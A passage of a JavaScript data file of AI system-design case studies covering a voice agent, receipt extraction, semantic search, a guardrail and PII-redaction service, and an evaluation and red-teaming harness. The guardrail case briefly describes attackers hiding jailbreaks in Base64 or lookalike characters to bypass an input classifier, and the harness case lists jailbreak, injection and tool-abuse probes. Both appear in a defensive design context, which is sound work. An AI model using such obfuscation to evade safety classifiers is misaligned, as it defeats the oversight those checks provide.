                impact: "Shared vendor quota gets exhausted for all other tenants (noisy-neighbor outage).",
                recovery: "Per-tenant Redis TPM bucket rejects excess requests with `429 Retry-After` at the edge; anomaly detector trips tenant kill switch within 60s."
            },
            {
                failure: "Redis quota cluster temporarily unreachable",
                impact: "Hard fail-closed blocks all production AI features; naive fail-open risks runaway spend.",
                recovery: "Gracefully fall back to per-pod local conservative in-memory token buckets (e.g., 1/N of tenant limit) until Redis recovers."
            }
        ]
    },

    /* ========================================================================
       CASE 06: Real-Time Voice AI Assistant
    ======================================================================== */
    {
        id: "case-06-voice-ai",
        number: "CASE 06",
        title: "Real-Time Voice AI Assistant (Full-Duplex Low Latency)",
        tags: ["Inference", "Agents", "LLD"],
        tagline:
            "Sub-700ms turn-taking voice agent over WebRTC pipelining Silero VAD, streaming ASR, fast LLM with speculative decoding, clause-level streaming TTS, and <150ms barge-in.",
        keyMetrics: [
            { label: "Voice-to-Voice", value: "p95 < 750 ms" },
            { label: "Barge-In Cut", value: "< 150 ms Interrupt" },
            { label: "Transport", value: "WebRTC UDP (Opus)" },
            { label: "Concurrency", value: "10k Live Calls" }
        ],
        functionalReqs: [
            "Natural full-duplex spoken conversation over browser/mobile/PSTN SIP telephony.",
            "Instant Barge-In: if user interrupts mid-sentence, AI immediately stops speaking and listens.",
            "Semantic End-of-Turn (EoT) detection so AI doesn't cut off users during natural 'umm...' pauses.",
            "Live tool calling during calls (e.g., check appointment slot) with natural filler audio ('Let me pull that up...')."
        ],
        nonFunctionalReqs: [
            "End-to-end speech-to-speech latency budget (from user stopping speech to first AI audio frame): target 550ms, p95 < 800ms.",
            "Audio packet loss resilience via Opus FEC over WebRTC (never TCP HTTP polling).",
            "Clean echo cancellation (AEC) so the AI's own voice doesn't falsely trigger barge-in."
        ],
        capacityMath:
            `1. Strict 700ms Voice-to-Voice Latency Budget Breakdown:
   - Network WebRTC uplink + jitter buffer:           40 ms
   - VAD + Semantic End-of-Turn silence detection:   180 ms
   - Streaming ASR finalization (already running):    60 ms
   - Fast LLM TTFT + first clause (~8 tokens):       220 ms
   - Streaming TTS Time-to-First-Audio-Byte:         120 ms
   - Network WebRTC downlink:                         40 ms
   ---------------------------------------------------------
   TOTAL END-TO-END VOICE LATENCY:                  ~660 ms (human conversation feels natural < 800ms!).
2. Bandwidth & Compute (10,000 concurrent calls):
   - Opus audio @ 32 kbps bidirectional = 640 Mbps aggregate media traffic across LiveKit/SFU nodes.
   - Speech duty cycle ≈ 35% active LLM/TTS time -> ~3,500 active streams -> ~18× H100s (8B LLM) + ~20× L4s (ASR + TTS).`,
        hldFlow: [
            "Client connects via WebRTC (Opus 24kHz) to regional Media Edge (LiveKit / SFU) with browser Acoustic Echo Cancellation (AEC) enabled.",
            "Audio frames stream continuously into lightweight local Silero VAD (every 20ms frame) AND Streaming ASR (Deepgram/Whisper-Streaming) in parallel.",
            "Semantic End-of-Turn (EoT) classifier inspects partial transcript + prosody pause to distinguish 'I am thinking...' from a completed turn.",
            "Upon EoT, Voice Orchestrator dispatches concise spoken-style prompt (short sentences, no Markdown bullets!) to a fast regional LLM (8B–14B or Flash tier).",
            "Sentence/Clause Chunker streams the very first complete phrase (comma/period/8–12 tokens) straight into Streaming TTS (Cartesia/ElevenLabs/Kokoro) over a persistent WebSocket.",
            "TTS streams raw PCM/Opus audio chunks back into the WebRTC track immediately. If VAD detects fresh human speech > 80ms while AI is speaking, Orchestrator fires `CANCEL_TURN`: flushes WebRTC audio buffer, aborts LLM/TTS streams, and records exact spoken-text cutoff in history."
        ],
        lld: {
            entities:
                `voice_sessions (call_id UUID PK, rtc_room_id TEXT, turn_seq INT, state ENUM, barge_in_count INT, avg_e2e_ms INT)
voice_turns (turn_id UUID PK, call_id UUID, user_transcript TEXT, full_llm_text TEXT, actually_spoken_text TEXT, interrupted_at_ms INT NULL)`,
            stateMachine:
                "LISTENING -> USER_SPEAKING -> END_OF_TURN_EVAL -> THINKING_LLM -> SPEAKING_TTS -> (VAD_INTERRUPT -> CANCEL_AND_TRUNCATE -> USER_SPEAKING | AUDIO_DONE -> LISTENING).",
            concurrency:
                "Monotonic `turn_epoch` counter per call: every ASR/LLM/TTS chunk carries `turn_epoch`; on barge-in, `turn_epoch++` immediately discards all stale in-flight packets from the previous epoch.",
            apiAndToolContracts:
                `Internal Pipeline Control Event (Cancel on Barge-In):
{ "event": "BARGE_IN", "call_id": "c_881", "aborted_epoch": 4, "new_epoch": 5, "spoken_chars_confirmed": 42 }
// Critical LLD detail: Save ONLY the 42 chars actually played to the user in conversation history,
// NOT the 200 chars the LLM generated ahead—otherwise the AI thinks it said things the user never heard!`
        },
        tradeOffs: [
            {
                decision: "Cascaded Pipeline (ASR -> LLM -> TTS) vs. Speech-to-Speech Native Model",
                chosen: "Cascaded Streaming Pipeline (with optional S2S upgrade path)",
                rejected: "Batch non-streaming Whisper + REST TTS",
                rationale: "Cascaded streaming hits ~650ms today while preserving full deterministic control over RAG, tool schemas, guardrails, and transcript audit logs."
            },
            {
                decision: "Media Transport",
                chosen: "WebRTC (UDP + Opus)",
                rejected: "WebSockets over TCP for audio",
                rationale: "TCP head-of-line blocking causes robotic 1–2 second audio freezes on cellular packet loss; UDP drops a single 20ms frame cleanly."
            }
        ],
        technicalTerms: [
            { term: "VAD & Barge-In", plain: "Real-time speech detection that immediately halts AI playback when the user interrupts." },
            { term: "End-of-Turn (EoT)", plain: "Detecting when a speaker actually finished their thought versus briefly pausing to think." },
            { term: "WebRTC SFU", plain: "Low-latency UDP media router forwarding real-time audio tracks with minimal delay." }
        ],
        failureModes: [
            {
                failure: "Background noise or speaker echo triggers false barge-in loops",
                impact: "AI keeps cutting itself off every two seconds.",
                recovery: "Enable WebRTC AEC + Krisp/RNNoise denoising before VAD; require >= 100ms sustained speech energy + ASR non-empty word confirmation before canceling playback."
            },
            {
                failure: "Synchronous tool call takes 2.5 seconds during live phone call",
                impact: "Dead silence makes caller think the line dropped ('Hello? Are you there?').",
                recovery: "Emit immediate pre-cached natural filler audio ('One moment while I check your booking...') once tool latency crosses 500ms."
            },
            {
                failure: "LLM generates Markdown tables or URLs in voice mode",
                impact: "TTS awkwardly reads out 'pipe dash dash pipe https colon slash slash...'",
                recovery: "Enforce voice-normalized system prompt + lightweight regex/SSML normalizer converting numbers, currencies, and dates into spoken English before TTS."
            }
        ]
    },

    /* ========================================================================
       CASE 07: Multimodal Document & Receipt Extraction Pipeline
    ======================================================================== */
    {
        id: "case-07-multimodal-doc",
        number: "CASE 07",
        title: "Multimodal Document & Receipt Extraction Pipeline",
        tags: ["Inference", "Safety & Evals", "Infra & Cost"],
        tagline:
            "High-accuracy async pipeline extracting structured JSON from messy invoices, receipts, and forms using tiered OCR + Vision-Language Models (VLMs), deterministic math checks, and confidence-based human review.",
        keyMetrics: [
            { label: "Throughput", value: "500k Pages / Day" },
            { label: "Auto-STP Rate", value: "88% Straight-Through" },
            { label: "Field Accuracy", value: "99.4% Post-Check" },
            { label: "Cost / Page", value: "~$0.0028 Blended" }
        ],
        functionalReqs: [
            "Ingest PDFs, mobile photos (skewed/crumpled receipts), and multi-page scanned invoices up to 50 pages.",
            "Extract strict typed JSON (vendor, GST/tax ID, line items, unit prices, tax, grand total) with bounding-box coordinates for UI verification.",
            "Run deterministic arithmetic & business validations (sum of line items + tax == grand total).",
            "Route low-confidence or math-mismatch documents to a Human-in-the-Loop (HITL) review queue with highlighted fields."
        ],
        nonFunctionalReqs: [
            "Async SLA: single receipt < 8s p95; 50-page PDF < 60s p95; bulk batch jobs processed without starving interactive uploads.",
            "Zero silent financial corruption—prefer routing to human review over emitting a wrong invoice total.",
            "GDPR/SOC2 encrypted object storage with configurable 30-day auto-purge."
        ],
        capacityMath:
            `1. Daily Page Volume & Image Token Math:
   - 500,000 pages/day (~5.8 pages/sec avg, ~25 pages/sec peak).
   - Vision-Language Model tiling (e.g., 1024×1024 high-res page ≈ 1,100–1,500 vision tokens + 400 prompt tokens = ~1,700 input tokens, 450 JSON output tokens).
2. Tiered Escalation Savings:
   - Tier 1 (75% clean digital PDFs / standard receipts): Fast OCR (PaddleOCR/Textract) + Small Text LLM ($0.0008/page).
   - Tier 2 (25% handwritten, skewed, complex multi-column tables): Vision-Language Model (VLM) with Structured Outputs ($0.0085/page).
   - Blended cost = (0.75 × $0.0008) + (0.25 × $0.0085) = $0.00273/page (~$41k/mo vs. $127k/mo if sending 100% to Frontier VLM).`,
        hldFlow: [
            "Client uploads file directly to S3/GCS via Pre-Signed URL -> S3 event enqueues `doc_job_id` onto Kafka / SQS (separate Interactive vs. Batch queues).",
            "Pre-Processor normalizes PDF pages to 200 DPI PNGs, auto-deskews/rotates camera images, and computes file SHA-256 for exact duplicate-invoice detection.",
            "Quality & Complexity Router inspects native PDF text layer + blur score: clean digital docs go to Fast Layout-OCR + Small LLM; scanned/complex tables route directly to VLM.",
            "Extractor invokes LLM/VLM with strict JSON Schema Structured Outputs returning both values AND field-level bounding-box / logprob confidence scores.",
            "Deterministic Validator runs arithmetic invariants (`abs(sum(line_items) + tax - total) <= 0.01`), date sanity, currency codes, and vendor master lookup.",
            "Decision Gate: if all invariants pass AND min field confidence >= 0.92 -> emit `EXTRACTED_AUTO` webhook; otherwise enqueue to HITL Review UI with side-by-side image bounding boxes. Human corrections feed weekly fine-tuning / golden eval dataset."
        ],
        lld: {
            entities:
                `extraction_jobs (job_id UUID PK, tenant_id UUID, file_sha256 TEXT, doc_type TEXT, status ENUM, tier_used TEXT, confidence_min FLOAT, math_valid BOOL)
extracted_fields (job_id UUID, page_no INT, field_path TEXT, value_json JSONB, bbox_norm FLOAT[4], confidence FLOAT, human_corrected BOOL)`,
            stateMachine:
                "UPLOADED -> PREPROCESSED -> EXTRACTING_TIER1 -> (LOW_CONF -> ESCALATED_VLM) -> VALIDATING -> (AUTO_APPROVED | NEEDS_HUMAN_REVIEW -> HUMAN_APPROVED) -> WEBHOOK_DELIVERED.",
            concurrency:
                "Idempotent job deduplication on `(tenant_id, file_sha256)`; multi-page PDFs fan out pages in parallel across workers and aggregate with a barrier counter in Redis/Postgres.",
            apiAndToolContracts:
                `Structured Output Schema & Deterministic Check:
{
  "vendor_name": { "val": "Acme Cloud", "conf": 0.98, "bbox": [0.1, 0.05, 0.4, 0.09] },
  "line_items": [ { "desc": "GPU Hours", "qty": 10, "unit_price": 3.50, "line_total": 35.00 } ],
  "tax_amount": 6.30,
  "grand_total": 41.30
}
// Validator invariant: sum(line_total) + tax_amount === grand_total (41.30 === 41.30 -> PASS)`
        },
        tradeOffs: [
            {
                decision: "OCR+LLM vs. End-to-End VLM",
                chosen: "Cascaded Hybrid (Fast OCR+Small LLM -> VLM Escalation on hard pages)",
                rejected: "Sending every clean digital PDF through a Frontier VLM",
                rationale: "Cuts inference cost 3× and latency 2× while preserving VLM accuracy on handwriting, stamps, and nested tables."
            },
            {
                decision: "Accuracy Assurance",
                chosen: "Deterministic math invariants + calibrated confidence HITL routing",
                rejected: "Trusting raw LLM self-reported 'confidence: 99%' text",
                rationale: "LLMs are poorly calibrated when asked in prose; deterministic math cross-checks catch ~80% of subtle digit errors (e.g., `8` read as `3`)."
            }
        ],
        technicalTerms: [
            { term: "VLM (Vision-Language Model)", plain: "Multimodal model that reads raw image pixels directly alongside text prompts." },
            { term: "STP (Straight-Through Processing)", plain: "Percentage of documents fully extracted and approved with zero human touch." },
            { term: "Structured Outputs", plain: "Constrained decoding guaranteeing the extracted JSON matches the exact target schema." }
        ],
        failureModes: [
            {
                failure: "Multi-page invoice splits one line-item table across pages 2 and 3",
                impact: "Parallel per-page extraction misses table headers on page 3 and drops subtotal continuity.",
                recovery: "Pass previous page's detected table header schema as lightweight context to page N, and run document-level aggregation validator after all pages finish."
            },
            {
                failure: "Blurry mobile photo misreads `$180.00` as `$130.00`",
                impact: "Wrong reimbursement payout.",
                recovery: "Arithmetic invariant (`line_items + tax != total`) fails immediately -> triggers VLM escalation or routes directly to HITL review queue with highlighted mismatch."
            },
            {
                failure: "Bulk tenant uploads 100,000 archival PDFs at once",
                impact: "Starves interactive single-receipt mobile uploads.",
                recovery: "Separate Kafka/SQS queues by priority (Interactive P0 vs. Bulk Batch P2) with dedicated worker autoscale pools."
            }
        ]
    },

    /* ========================================================================
       CASE 08: Semantic Search & Recommendation Engine with Embeddings
    ======================================================================== */
    {
        id: "case-08-semantic-recs",
        number: "CASE 08",
        title: "Semantic Search & Recommendation Engine with Embeddings",
        tags: ["RAG", "Infra & Cost"],
        tagline:
            "Multi-stage retrieval-and-ranking engine serving 50M catalog items at 10,000 QPS using two-tower bi-encoders, compressed ANN vector indexes, real-time session features, and sub-100ms ranking.",
        keyMetrics: [
            { label: "Catalog Scale", value: "50M Items / 10k QPS" },
            { label: "End-to-End SLA", value: "p99 < 110 ms" },
            { label: "Index Strategy", value: "IVF-PQ / DiskANN + Rescore" },
            { label: "Freshness", value: "< 60s New/Out-of-Stock" }
        ],
        functionalReqs: [
            "Semantic product/content search understanding natural intent ('breathable running shoes for heel pain under $120').",
            "Personalized 'For You' recommendations blending long-term user affinity with real-time in-session clicks.",
            "Hard business filters (in-stock, region, price ceiling, seller rating) and diversity/deduplication rules.",
            "Cold-start handling for brand-new items and anonymous first-visit users."
        ],
        nonFunctionalReqs: [
            "p99 latency < 110ms across all retrieval, feature fetch, and ranking stages (NO slow generative LLM on the hot search path!).",
            "Peak throughput: 10,000 QPS with 99.99% availability.",
            "Out-of-stock or price changes reflected in < 60 seconds."
        ],
        capacityMath:
            `1. Vector Index Sizing (50M items, 768-dim embeddings):
   - Uncompressed float32 = 50M × 768 × 4 bytes = 153.6 GB raw (~210 GB in HNSW RAM!).
   - With IVF-PQ or Int8 SQ + NVMe DiskANN:
     50M × 768 × 1 byte (SQ8) = 38.4 GB (or ~12 GB with PQ64 compressed codes in RAM + full vectors on NVMe).
   - Sharded across 8 shards × 3 replicas = 24 search pods (~6 GB index RAM/pod -> huge OS page cache headroom).
2. Strict 110ms p99 Latency Budget:
   - Query intent/filter parse + Query Tower embed (ONNX/TensorRT GPU): 12 ms
   - Parallel ANN Vector (top 200) + BM25 Lexical (top 200) + Real-time User-Item CF: 28 ms
   - Feature Store fetch (Redis/ScyllaDB for ~300 unique candidates): 15 ms
   - Deep Ranking Model (LightGBM / DCNv2 neural ranker scoring 300 items): 35 ms
   - Business Re-ranking (diversity, sponsored slots, in-stock filter): 8 ms
   ------------------------------------------------------------------------
   TOTAL p99 LATENCY ≈ 98 ms.`,
        hldFlow: [
            "Offline Training: Two-Tower Bi-Encoder trained via contrastive learning (InfoNCE loss on user clicks/purchases + hard negatives) so Query/User Tower and Item Tower project into the same 768-dim space.",
            "Catalog Ingestion: New items stream through Kafka -> Item Tower computes embedding in <50ms -> upserts vector + mutable attributes (price, inventory) into sharded ANN + BM25 cluster.",
            "Online Stage 1 (Candidate Generation): Query/User Tower computes user+query vector on GPU -> fans out parallel searches to ANN Vector Index + BM25 + Collaborative Filtering -> gathers ~300–500 candidates.",
            "Online Stage 2 (Hydration & Deep Ranking): Fetch real-time item/user features (CTR, recent 10-min clicks, stock count) from low-latency Feature Store -> Deep Cross-Network / GBDT ranker predicts `P(click)` and `P(convert)` for all 300 candidates in one batched GPU/CPU pass.",
            "Online Stage 3 (Re-Ranking & Business Rules): Apply Maximal Marginal Relevance (MMR) for category diversity, drop out-of-stock items, enforce price constraints, and log exact impression rankings + propensity scores for unbiased offline training."
        ],
        lld: {
            entities:
                `item_vectors (item_id BIGINT PK, embedding VECTOR(768), category_id INT, price_cents INT, in_stock BOOL, model_ver SMALLINT)
user_session_features (user_id TEXT PK, recent_item_ids BIGINT[20], session_vec FLOAT[768], ttl_sec INT)
impression_log (req_id UUID, user_id TEXT, item_id BIGINT, rank_pos INT, score FLOAT, clicked BOOL, purchased BOOL)`,
            stateMachine:
                "Catalog Sync: `CREATED -> EMBEDDED -> SHARD_INDEXED -> INVENTORY_UPDATED -> DEACTIVATED`. Query Pipeline: `PARSED -> CANDIDATES_MERGED -> FEATURES_HYDRATED -> RANKED -> DIVERSIFIED`.",
            concurrency:
                "Separate mutable hot attributes (inventory, flash-sale price) into an in-memory bitmap/Redis overlay updated every second rather than re-indexing immutable item vectors on every stock tick.",
            apiAndToolContracts:
                `POST /v1/search/recommend
Body: { "user_id": "u_88", "query": "running shoes heel pain", "max_price": 12000, "limit": 24 }
// Notice: Hard filters (price <= 12000, in_stock = true) execute inside Stage 1 + verified in Stage 3;
// Generative LLM is ONLY used offline to enrich sparse product descriptions or expand long-tail queries asynchronously.`
        },
        tradeOffs: [
            {
                decision: "Search Path Architecture",
                chosen: "Two-Tower Bi-Encoder ANN + Deep Ranking Model (<100ms)",
                rejected: "LLM Cross-Encoder Reranking on 10,000 QPS",
                rationale: "Running an LLM at 10k QPS would cost millions/month and miss the 110ms p99 SLA by 10×; two-tower + lightweight ranker hits 98ms at 1/100th the cost."
            },
            {
                decision: "Inventory Updates",
                chosen: "Decoupled mutable stock bitmap separate from vector index",
                rejected: "Re-indexing vector embeddings on every stock change",
                rationale: "High-frequency stock ticks cause massive HNSW graph churn and GC pauses; separating mutable attributes keeps vector reads rock solid."
            }
        ],
        technicalTerms: [
            { term: "Two-Tower Bi-Encoder", plain: "Dual neural network encoding queries/users and catalog items separately into the same vector space." },
            { term: "IVF-PQ", plain: "Clustered and compressed vector index cutting RAM usage 8×–16× for tens of millions of items." },
            { term: "MMR Diversity", plain: "Maximal Marginal Relevance: penalizes near-duplicate top results so search pages show varied options." }
        ],
        failureModes: [
            {
                failure: "Embedding Feedback Loop / Popularity Bias",
                impact: "Top 1% bestselling items dominate all recommendations; new items get zero impressions (cold-start starvation).",
                recovery: "Reserve 10% exploration slots (epsilon-greedy / contextual bandits) and generate content-based text/image embeddings for new zero-click items immediately at ingestion."
            },
            {
                failure: "Feature Store timeout stalls Stage 2 Ranking",
                impact: "Search page times out completely during peak flash sale.",
                recovery: "Strict 20ms circuit timeout on Feature Store: fall back gracefully to Stage 1 Hybrid Vector+BM25 ranking + static popularity prior so users still get relevant results."
            },
            {
                failure: "Query Tower / Item Tower version skew during deploy",
                impact: "CTR drops 40% because new query vectors don't match old item vectors.",
                recovery: "Tag every vector shard with `model_ver`; run dual-index shadow backfill and switch query tower + shard alias atomically."
            }
        ]
    },
    /* ========================================================================
       CASE 09: AI Guardrails, Moderation & PII Redaction Service
    ======================================================================== */
    {
        id: "case-09-guardrails-pii",
        number: "CASE 09",
        title: "AI Guardrails, Moderation & PII Redaction Service",
        tags: ["Safety & Evals", "LLD", "Inference"],
        tagline:
            "Ultra-low-latency inline security sidecar running deterministic regex, ONNX NER PII tokenization, prompt-injection classifiers, streaming output checks, and tamper-evident audit logs.",
        keyMetrics: [
            { label: "Input Rail SLA", value: "p95 < 35 ms" },
            { label: "Throughput", value: "8,000 Peak RPS" },
            { label: "PII Recall", value: ">= 99.2% Critical" },
            { label: "False Refusal", value: "< 0.8% Benign" }
        ],
        functionalReqs: [
            "Detect and reversibly tokenize PII (SSNs, Aadhaar/PAN, credit cards, emails, phone numbers, names) before prompts leave the VPC.",
            "Classify direct/indirect prompt injections, jailbreaks, hate/self-harm/CSAM, and banned competitor/topic policies per tenant.",
            "Inspect streaming LLM output chunks incrementally without buffering the entire response until EOS.",
            "Write immutable policy-decision audit logs (hashed payloads, never plaintext PII) for SOC2/HIPAA/GDPR audits."
        ],
        nonFunctionalReqs: [
            "Input Guardrail p95 latency <= 35ms (runs concurrently with RAG retrieval so net TTFT overhead approaches 0ms).",
            "Streaming output detokenizer must handle split placeholders across arbitrary token boundaries with zero leaked `<PERSON_1>` fragments.",
            "Fail-closed for regulated healthcare/finance PII paths; configurable fail-open with alert for low-risk marketing chat."
        ],
        capacityMath:
            `1. Compute Sizing (8,000 Peak RPS, avg 1,500 input tokens / ~6 KB text):
   - Stage 1 (Deterministic Rust Regex + Aho-Corasick + Luhn check): ~0.8 ms CPU -> handles 100% of traffic trivially.
   - Stage 2 (Quantized INT8 ONNX DeBERTa Prompt-Injection + NER Classifier on TensorRT):
     1× NVIDIA L4 GPU processes ~450–550 sequences/sec at 15ms p95 (dynamic batch=16).
     8,000 RPS / 480 RPS/GPU ≈ 17× L4 GPUs (+30% N+1 headroom = 22× L4 GPUs).
2. Ephemeral PII Vault (Redis):
   - 8,000 RPS × 300s TTL = 2.4M active request vaults × ~1.5 KB encrypted AES-GCM map = ~3.6 GB RAM total.
3. Streaming Output Buffer:
   - Check rolling 250-char sentence windows + 24-char lookahead window for placeholder reassembly (< 3ms per flush).`,
        hldFlow: [
            "LLM Gateway invokes Guardrail Sidecar over gRPC concurrently with query embedding/RAG retrieval.",
            "Tier 1 (Deterministic <2ms): Rust engine strips zero-width Unicode obfuscation, runs Luhn card checks, regex secrets/API-key detection, and tenant blocklists.",
            "Tier 2 (Parallel ML <25ms): Batched TensorRT/ONNX models score Prompt Injection probability, Toxicity, and NER PII spans in parallel on L4 GPUs.",
            "PII Vault generates request-scoped typed placeholders (`<EMAIL_1>`, `<CARD_1>`), encrypts the bidirectional map with envelope KMS key in Redis (TTL 5m), and returns sanitized prompt.",
            "If Injection/Policy score exceeds tenant block threshold (e.g., >= 0.85), return deterministic refusal + emit security alert; borderline scores (0.60–0.85) pass with `FLAGGED_AUDIT` tag.",
            "On LLM SSE return path, Streaming Output Rail buffers a 24-char sliding lookahead to cleanly detokenize `<EMAIL_1>` back for authorized users while scanning sentences for secret leaks or unsafe Markdown exfiltration links."
        ],
        lld: {
            entities:
                `policy_configs (tenant_id UUID PK, pii_mode ENUM('REDACT','TOKENIZE','OFF'), injection_threshold FLOAT, fail_mode ENUM('CLOSED','OPEN'), custom_regex JSONB)
pii_vault_redis (key: "pii:{req_id}", value: AES256_GCM(map), ttl_sec: 300)
guardrail_audit (audit_id UUID PK, req_id UUID, tenant_id UUID, stage ENUM('IN','OUT'), decision ENUM('ALLOW','REDACT','BLOCK'), matched_rules TEXT[], latency_ms INT, ts TIMESTAMPTZ)`,
            stateMachine:
                "RECEIVED -> NORMALIZED -> DETERMINISTIC_SCANNED -> ML_CLASSIFIED -> (BLOCKED | SANITIZED_FORWARDED) -> OUTPUT_STREAM_CHECKED -> AUDIT_EMITTED.",
            concurrency:
                "Stateless gRPC workers with micro-batching queue (max wait 4ms or batch=16) to saturate GPU Tensor Cores without adding tail latency; per-request PII vault keys are write-once immutable.",
            apiAndToolContracts:
                `gRPC InputCheck Response:
{
  "decision": "SANITIZE",
  "sanitized_text": "Check invoice for <PERSON_1> sent to <EMAIL_1>.",
  "vault_ref": "pii:req_9941a",
  "scores": { "prompt_injection": 0.04, "toxicity": 0.01, "secret_leak": 0.00 },
  "entities_redacted": ["PERSON", "EMAIL"],
  "latency_ms": 24
}`
        },
        tradeOffs: [
            {
                decision: "Guardrail Model Size",
                chosen: "Specialized 100M–400M ONNX/TensorRT classifiers + Rust regex",
                rejected: "Calling a second Frontier LLM synchronously to check every prompt",
                rationale: "Using a Frontier LLM as a synchronous guardrail doubles cost and adds 500–900ms TTFT; specialized classifiers hit <30ms at 1/50th the cost."
            },
            {
                decision: "Output Moderation Strategy",
                chosen: "Sentence-window streaming checks + async deep audit",
                rejected: "Holding entire LLM response until EOS before displaying anything",
                rationale: "Full buffering destroys streaming UX (jumping TTFT from 0.5s to 8s); sentence-level checks catch policy violations within ~400ms while preserving fluid streaming."
            }
        ],
        technicalTerms: [
            { term: "PII Tokenization", plain: "Replacing sensitive personal info with reversible placeholders before text leaves your private network." },
            { term: "Sliding Lookahead Buffer", plain: "Holding the last ~24 characters of a token stream briefly so split placeholders reassemble cleanly." },
            { term: "Fail-Closed vs. Fail-Open", plain: "Blocking requests if the safety service fails (regulated data) vs. allowing traffic with alerts (low-risk)." }
        ],
        failureModes: [
            {
                failure: "Token stream splits `<EMAIL_1>` across two SSE chunks (`<EMA` + `IL_1>`)",
                impact: "Naive string-replace misses the placeholder and flashes `<EMAIL_1>` raw to the user.",
                recovery: "Maintain a tiny state-machine lookahead buffer whenever `<` appears in the stream; flush immediately once `>` closes or non-placeholder chars appear."
            },
            {
                failure: "Base64 / Homoglyph / Multilingual obfuscation bypasses English-only classifier",
                impact: "Attacker encodes jailbreak in Base64 or Cyrillic lookalike characters.",
                recovery: "Run Unicode NFKC normalization, zero-width char stripping, and Base64/hex decode inspection in Tier 1 before feeding text to multilingual DeBERTa/Llama-Guard."
            },
            {
                failure: "Over-sensitive policy rail causes 12% false refusals on legitimate IT queries",
                impact: "Developers get blocked asking 'How do I kill a hung Docker container?'.",
                recovery: "Calibrate per-tenant thresholds on domain benign negatives, log all blocks for weekly precision tuning, and separate 'security attack' from 'benign technical jargon'."
            }
        ]
    },

    /* ========================================================================
       CASE 10: Automated Evaluation, Red-Teaming & Regression Harness
    ======================================================================== */
    {
        id: "case-10-eval-harness",
        number: "CASE 10",
        title: "Automated Evaluation, Red-Teaming & Regression Harness",
        tags: ["Safety & Evals", "Agents", "Infra & Cost"],
        tagline:
            "Continuous CI/CD and production quality platform combining versioned golden datasets, deterministic assertions, calibrated LLM-as-a-Judge grading, adversarial red-teaming, and drift alerts.",
        keyMetrics: [
            { label: "CI Eval Suite", value: "500 Cases in < 4 min" },
            { label: "Online Sample", value: "2% Random + 100% Thumbs-Down" },
            { label: "Judge Agreement", value: "Cohen's Kappa >= 0.82" },
            { label: "Release Gate", value: "Blocks >= 2% Drop" }
        ],
        functionalReqs: [
            "Run versioned offline benchmark suites automatically on every Pull Request modifying prompts, retrieval parameters, tool schemas, or model snapshots.",
            "Execute multi-turn automated Red-Teaming attacks (jailbreaks, indirect injections, tool-abuse probes) before major releases.",
            "Continuously sample live production traces asynchronously to score RAGAS Faithfulness, Relevance, and policy adherence.",
            "Compare candidate vs. baseline side-by-side with statistical significance tests (bootstrap p-values) and one-click promotion from failed traces into golden datasets."
        ],
        nonFunctionalReqs: [
            "CI PR feedback loop < 4 minutes for 500 test cases via parallel worker fan-out.",
            "Zero judge drift: pin exact judge model snapshot + temperature=0 + position-swap pairwise judging to eliminate order bias.",
            "Reproducible runs: store exact `prompt_sha`, `index_snapshot_id`, `dataset_version`, and raw rubric reasoning."
        ],
        capacityMath:
            `1. Offline CI Volume (40 PRs/day × 500 test cases = 20,000 eval executions/day):
   - Fan out 50 concurrent workers per PR -> 500 cases × 6s avg / 50 = ~60s execution + 40s grading = < 2 min PR check!
   - Token cost per 500-case PR (3k in + 500 out target + 3.5k in + 150 out judge):
     Target ≈ 1.5M in / 250k out (~$3.75); Judge ≈ 1.75M in / 75k out (~$3.08) -> ~$6.83 per PR (~$5.5k/mo).
2. Online Continuous Trace Grading (1M prod turns/day):
   - 2% random sample (20k/day) + ~1% user thumbs-down (10k/day) = 30k judged traces/day (900k/mo).
   - 900k × (3k in @ $1.50/1M + 150 out @ $6/1M) = $4,050 + $810 = $4,860/mo.
   - 100% of traffic gets $0 deterministic checks (latency, JSON schema, citation ID existence, refusal rate).`,
        hldFlow: [
            "Golden Dataset Store (Git/Postgres versioned) holds curated slices: Happy Path, Unanswerable (Abstention), Multi-Hop RAG, Tool Edge Cases, and Adversarial Red-Team Prompts.",
            "CI Trigger: PR opens -> Eval Orchestrator spins up isolated target pipeline (with mocked write-tools!) and runs all 500 test inputs in parallel with rate-limit-aware workers.",
            "Grading Funnel: Layer 1 runs fast deterministic unit assertions (JSON schema, exact tool called, latency < SLA, regex citation check); Layer 2 runs Calibrated LLM-as-a-Judge with explicit 1–5 rubrics and pairwise A/B position-swapping.",
            "Statistical Gate computes paired bootstrap confidence intervals vs. main branch; blocks merge if Faithfulness drops >2%, Tool Accuracy <97%, or any Critical Red-Team attack succeeds.",
            "Online Loop: Production OTel traces stream to Kafka -> Async Sampler selects 2% random + 100% negative feedback -> runs Reference-Free Faithfulness & Toxicity judges -> writes metrics to ClickHouse.",
            "Drift Monitor tracks 7-day rolling averages; significant drops fire PagerDuty/Slack alerts with worst-scoring trace clusters ready for 1-click addition to the Golden Dataset."
        ],
        lld: {
            entities:
                `eval_datasets (dataset_id UUID, version INT, slice_tag TEXT, input_json JSONB, expected_tools JSONB, ground_truth TEXT, is_adversarial BOOL)
eval_runs (eval_run_id UUID PK, git_sha TEXT, prompt_hash TEXT, model_snapshot TEXT, status ENUM, summary_metrics JSONB)
eval_scores (eval_run_id UUID, case_id UUID, metric_name TEXT, score FLOAT, passed BOOL, judge_rationale TEXT, latency_ms INT)`,
            stateMachine:
                "Eval Job: `QUEUED -> EXECUTING_TARGET -> GRADING_DETERMINISTIC -> GRADING_LLM_JUDGE -> COMPUTING_STATS -> PASSED | BLOCKED_REGRESSION`.",
            concurrency:
                "Worker pool uses a dedicated non-prod Eval API key and isolated TPM token bucket so CI bursts NEVER throttle live customer production quotas.",
            apiAndToolContracts:
                `Pairwise Judge Anti-Bias Protocol:
// Run Judge twice per comparison: (A=Baseline, B=Candidate) AND (A=Candidate, B=Baseline).
// Count a "Win" ONLY if Candidate wins in BOTH orders; otherwise mark "Tie" to eliminate position bias.
Judge Output Schema (Structured Outputs):
{ "reasoning": "Candidate cited doc_4 accurately; baseline invented a 60-day rule.", "faithfulness_1_to_5": 5, "unsupported_claims": [] }`
        },
        tradeOffs: [
            {
                decision: "Evaluation Rubric Format",
                chosen: "Binary Pass/Fail + Narrow 1–5 Anchored Criteria + Pairwise Position Swap",
                rejected: "Vague 'Rate this answer 1–100' prompts",
                rationale: "LLMs give noisy, clustered scores on 1–100 scales (everything gets 85); binary checklists and concrete rubrics achieve >0.82 agreement with human experts."
            },
            {
                decision: "Agent Tool Execution in Eval",
                chosen: "Deterministic Recorded/Mocked Tool Fixtures for CI",
                rejected: "Hitting live external APIs during PR evals",
